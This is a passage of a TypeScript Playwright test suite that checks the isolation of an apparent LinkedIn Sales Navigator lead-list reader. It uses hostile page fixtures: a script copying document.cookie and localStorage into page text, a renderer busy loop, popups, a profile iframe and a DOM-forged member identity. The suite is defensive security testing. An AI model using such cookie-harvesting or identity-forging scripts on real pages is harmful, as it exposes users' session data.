      row('urn:li:fs_salesProfile:(bad)', 'Bad Key'),
      row(leadId(3), '   '),
      row(leadId(4), 'Sales Link', 'T', '<a href="https://www.linkedin.com/sales/lead/ACwAAA4x,NAME_SEARCH,tok">p</a><span data-x--lead-degree>9</span><time datetime="garbage"></time>'),
    ].join('');
    const s = await secure(new Map([[P0.pageUrl, html(fixture({ rows }))]]));
    const out: any = await s.reader.readPage(CMD);
    expect(keysOf(out)).toEqual([leadId(1), leadId(4)]);
    expect(out.leads[1].public_profile_url).toBeUndefined();
    expect(out.leads[1].connection_degree).toBeUndefined();
    expect(out.leads[1].saved_at).toBeUndefined();
    await s.h.close();
  });

  it('9.12 a page copying cookies / storage into row text: the HttpOnly session cookie never appears in the result; control: the cookie IS in the context and the script DID run', async () => {
    const storageState = {
      cookies: [
        { name: 'li_at', value: 'SECRETHTTPONLY123', domain: '.linkedin.com', path: '/', expires: -1, httpOnly: true, secure: true, sameSite: 'None' },
        { name: 'JSESSIONID', value: 'SECRETJS456', domain: '.linkedin.com', path: '/', expires: -1, httpOnly: false, secure: true, sameSite: 'None' },
      ],
      origins: [],
    };
    const body = `<script>document.querySelector('[data-anonymize="title"]').textContent = 'C:' + document.cookie + ' L:' + JSON.stringify(localStorage);</script>`;
    const logs: string[] = [];
    const spies = (['log', 'info', 'warn', 'error'] as const).map((m) => jest.spyOn(console, m).mockImplementation((...a: unknown[]) => { logs.push(a.map(String).join(' ')); }));
    const s = await secure(new Map([[P0.pageUrl, html(fixture({ body }))]]), { storageState });
    const out: any = await s.reader.readPage(CMD);
    const text = JSON.stringify(out);
    expect(text).not.toContain('SECRETHTTPONLY123');
    expect(logs.join('\n')).not.toContain('SECRETHTTPONLY123');
    // CONTROL: the session cookie was really there, and the page script really wrote document.cookie into the row
    expect((await s.h.context.cookies()).find((c: any) => c.name === 'li_at')?.value).toBe('SECRETHTTPONLY123');
    // review LOW 8 - what the BOUNDARY provides (not merely what HttpOnly provides):
    //  (1) OUR code cannot read the HttpOnly session cookie either: the isolated world's document.cookie lacks it
    const ours = await s.h.target.evaluator.evaluateJson('document.cookie');
    expect(ours.ok).toBe(true);
    expect((ours as any).json).toContain('SECRETJS456');            // the world really reads cookies (control)
    expect((ours as any).json).not.toContain('SECRETHTTPONLY123');
    //  (2) no cookie value reaches diagnostics: the route guard's and the proxy's records are hosts / verdicts only
    expect(JSON.stringify({ blocked: s.h.blockedHosts(), egress: secureLaunch.egress.stats() })).not.toMatch(/SECRET/);
    //  (3) every field the page can fill is bounded by the schema (title <= 300)
    expect(out.leads[0].title.length).toBeLessThanOrEqual(300);
    //  STATED LIMIT: a NON-HttpOnly value (JSESSIONID, localStorage) the page writes into a row DOES flow into the
    //  lead text (RESULT-REPORTING 12.15) - asserted so the limit cannot silently change
    expect(out.leads[0].title).toContain('SECRETJS456');
    for (const sp of spies) sp.mockRestore();
    await s.h.close();
  });

  // ---------------------------------------------------------------- 9.13 - 9.14: liveness
  it('9.13 a renderer busy-loop: the bounded evaluate answers unknown/page_unconfirmed within the deadline and the page is not reused; control: the same page without the loop is read', async () => {
    const ok = await secure(new Map([[P0.pageUrl, html(fixture())]]), { evalDeadlineMs: 2_000 });
    expect(await ok.reader.readPage(CMD)).toMatchObject({ outcome: 'ok' });
    await ok.h.close();
    const body = `<script>document.addEventListener('DOMContentLoaded', function(){ setTimeout(function(){ var t = Date.now(); while (Date.now() - t < 20000) {} }, 0); });</script>`;
    const s = await secure(new Map([[P0.pageUrl, html(fixture({ body }))]]), { evalDeadlineMs: 2_000 });
    const t = Date.now();
    const out = await s.reader.readPage(CMD).catch((e: Error) => ({ threw: e.message }));
    expect(Date.now() - t).toBeLessThan(2_000 + 12_000);
    expect(out).toMatchObject({ outcome: 'unknown', unknownCode: 'page_unconfirmed', leads: [] });
    for (let i = 0; i < 20 && !s.h.target.isClosed(); i += 1) await waitMs(250);
    expect(s.h.target.isClosed()).toBe(true);
    await s.h.close();
  });

  it('9.14 a popup opened by the page is closed at once; control: unprotected, the popup stays open', async () => {
    const body = `<script>window.open('https://www.linkedin.com/sales/home', '_blank');</script>`;
    const fx: Fx = new Map([[P0.pageUrl, html(fixture({ body }))], [SALESNAV_IDENTITY_PAGE, html('<html><body>popup</body></html>')]]);
    const s = await secure(fx);
    await s.reader.readPage(CMD);
    await waitMs(1_500);
    expect(s.h.context.pages()).toHaveLength(1);
    // review MEDIUM 3: the popup's FIRST request never left the browser (aborted as another page's request)
    expect(s.requested).not.toContain(SALESNAV_IDENTITY_PAGE);
    expect(s.h.blockedHosts()).toContain('www.linkedin.com');
    await s.h.close();
    const c = await unprotected(fx);
    unprotectedRequested.length = 0;
    await c.page.goto(P0.pageUrl);
    await waitMs(1_500);
    expect(c.context.pages().length).toBeGreaterThan(1);
    expect(unprotectedRequested).toContain(SALESNAV_IDENTITY_PAGE);
    await c.context.close();
  });

  it('9.22 an iframe navigating to a LinkedIn PROFILE (an allowed host, NOT an allowed navigation) is aborted; control: unprotected, the profile is requested', async () => {
    const PROFILE = 'https://www.linkedin.com/in/someone/';
    const body = `<iframe src="${PROFILE}"></iframe>`;
    const fx: Fx = new Map([[P0.pageUrl, html(fixture({ body }))], [PROFILE, html('<html><body>a profile view</body></html>')]]);
    const s = await secure(fx);
    expect(keysOf(await s.reader.readPage(CMD))).toEqual([leadId(1), leadId(2)]);
    await waitMs(1_000);
    expect(s.requested).not.toContain(PROFILE);
    expect(s.h.blockedHosts()).toContain('www.linkedin.com');
    await s.h.close();
    const c = await unprotected(fx);
    unprotectedRequested.length = 0;
    await c.page.goto(P0.pageUrl);
    await waitMs(1_000);
    expect(unprotectedRequested).toContain(PROFILE);
    await c.context.close();
  });

  // ---------------------------------------------------------------- 9.20 - 9.21: identity forged in the DOM (review MEDIUM 2)
  const forgeMe = `<script>document.querySelector('code').textContent = ${JSON.stringify(JSON.stringify({ data: { $type: 'com.linkedin.voyager.common.Me', dashEntityUrn: URN, plainId: 1 }, included: [] }))};</script>`;
  it('9.20 a list page whose server bytes name ANOTHER member, rewritten in the DOM to the acting member: never read; control: the isolated-world DOM read IS fooled', async () => {
    const s = await secure(new Map([[P0.pageUrl, html(fixture({ member: OTHER, body: forgeMe }))]]));
    const out = await s.reader.readPage(CMD);
    expect(out).not.toMatchObject({ outcome: 'ok' });
    // re-review LOW 1: the server names another member -> member_mismatch FIRST (not the softer 'conflict')
    expect(out).toMatchObject({ engineStop: 'close', status: 'refused', code: 'member_mismatch' });
    // FAILING CONTROL: the DOM (even read from the isolated world) says the acting member - only the server bytes do not
    expect(await s.h.target.evaluator.evaluateJson(readerExpression(SCRIPT, 'R.readMemberUrn(document)'))).toEqual({ ok: true, json: JSON.stringify(URN) });
    await s.h.close();
  });
  it('9.21 the neutral identity page forged in the DOM: openSalesNavReaderSession refuses ACCOUNT_MISMATCH (mismatch before conflict) and never opens the list; control: the DOM claims the acting member', async () => {
    const requested: string[] = [];
    const fx: Fx = new Map([
      [SALESNAV_IDENTITY_PAGE, html(`<!doctype html><html><body>${meCode(OTHER)}${forgeMe}</body></html>`)],
      [P0.pageUrl, html(fixture())],
    ]);
    const r = await openSalesNavReaderSession({
      actingMemberUrn: URN, urlKind: 'lead_list', storageState: undefined, playwright: PW, closeTimeoutMs: 60_000,
      deps: {
        proxy: { lookup: async () => ['127.0.0.1'] },
        onContext: async (h) => {
          await h.context.route('**/*', (route: any) => {
            const u = route.request().url();
            requested.push(u);
            const f = fx.get(u);
            return f ? route.fulfill(f) : route.fallback();
          });
        },
      },
    });
    expect(r).toEqual({ ok: false, code: 'RPA_SESSION_ACCOUNT_MISMATCH', targetVisited: false, identityPageVisited: true });
    expect(requested).not.toContain(P0.pageUrl);
    // FAILING CONTROL: the same page's DOM, read in an isolated world, claims the acting member
    const c = await secure(fx);
    await c.h.target.navigate(SALESNAV_IDENTITY_PAGE, 10_000);
    expect(await c.h.target.evaluator.evaluateJson(readerExpression(SCRIPT, 'R.readMemberUrn(document)'))).toEqual({ ok: true, json: JSON.stringify(URN) });
    await c.h.close();
  });

  // ---------------------------------------------------------------- 9.18 - 9.19: tenancy and parity
  it('9.18 two organizations: distinct contexts - a cookie of A is absent in B; control: it is present in A', async () => {
    const st = (v: string) => ({ cookies: [{ name: 'org', value: v, domain: '.linkedin.com', path: '/', expires: -1, httpOnly: false, secure: true, sameSite: 'None' }], origins: [] });
    const fx: Fx = new Map([[P0.pageUrl, html(fixture())]]);
    const a = await secure(fx, { storageState: st('ORG-A-VALUE') });
    const b = await secure(fx, { storageState: st('ORG-B-VALUE') });
    expect(a.h.context).not.toBe(b.h.context);
    const ca = JSON.stringify(await a.h.context.cookies());
    const cb = JSON.stringify(await b.h.context.cookies());
    expect(ca).toContain('ORG-A-VALUE');
    expect(cb).not.toContain('ORG-A-VALUE');
    expect(cb).toContain('ORG-B-VALUE');
    await a.h.close();
    await b.h.close();
  });

  it('9.19 parity: the isolated-world read equals the extension-equivalent read of the same bytes (JSDOM content-script world); control: a different fixture differs', async () => {
    const page = fixture();
    const jsdomRead = (h: string) => {
      const win = new JSDOM(h, { url: P0.pageUrl, runScripts: 'outside-only' }).window as unknown as { eval: (s: string) => unknown };
      win.eval(SCRIPT);
      return JSON.parse(JSON.stringify(win.eval(`omnivyraSalesNavReader.readSalesNavPage(document, location.href, ${JSON.stringify(PARAMS)})`)));
    };
    const s = await secure(new Map([[P0.pageUrl, html(page)]]));
    const out: any = await s.reader.readPage(CMD);
    const ext = jsdomRead(page);
    expect(out.leads).toEqual(ext.leads);
    expect(out.hasNextPage).toBe(typeof ext.has_next_page === 'boolean' ? ext.has_next_page : null);
    expect(jsdomRead(fixture({ rows: row(leadId(9), 'Other') })).leads).not.toEqual(out.leads);
    await s.h.close();
  });

  // ---------------------------------------------------------------- openSalesNavReaderSession (the only launch site)
  it('openSalesNavReaderSession: identity on the NEUTRAL page first; a wrong member is refused with the list NEVER requested; control: the right member reads the list', async () => {
    const runSession = async (member: string) => {
      const requested: string[] = [];
      const fx: Fx = new Map([
        [SALESNAV_IDENTITY_PAGE, html(`<!doctype html><html><body>${meCode(member)}</body></html>`)],
        [P0.pageUrl, html(fixture())],
      ]);
      const r = await openSalesNavReaderSession({
        actingMemberUrn: URN, urlKind: 'lead_list', storageState: undefined, playwright: PW, closeTimeoutMs: 60_000,
        deps: {
          proxy: { lookup: async () => ['127.0.0.1'] },
          onContext: async (h) => {
            await h.context.route('**/*', (route: any) => {
              const u = route.request().url();
              requested.push(u);
              const f = fx.get(u);
              return f ? route.fulfill(f) : route.fallback();
            });
          },
        },
      });
      return { r, requested };
    };
    const bad = await runSession(OTHER);
    expect(bad.r).toEqual({ ok: false, code: 'RPA_SESSION_ACCOUNT_MISMATCH', targetVisited: false, identityPageVisited: true });
    expect(bad.requested).toContain(SALESNAV_IDENTITY_PAGE);
    expect(bad.requested).not.toContain(P0.pageUrl);

    const good = await runSession(URN);
    expect(good.r.ok).toBe(true);
    if (good.r.ok) {
      expect(good.r.isAvailable()).toBe(true);
      const out = await good.r.readPage(CMD);
      expect(keysOf(out)).toEqual([leadId(1), leadId(2)]);
      await good.r.close();
      expect(good.r.isAvailable()).toBe(false);
    }
    expect(good.requested.indexOf(SALESNAV_IDENTITY_PAGE)).toBeLessThan(good.requested.indexOf(P0.pageUrl));
  });
});
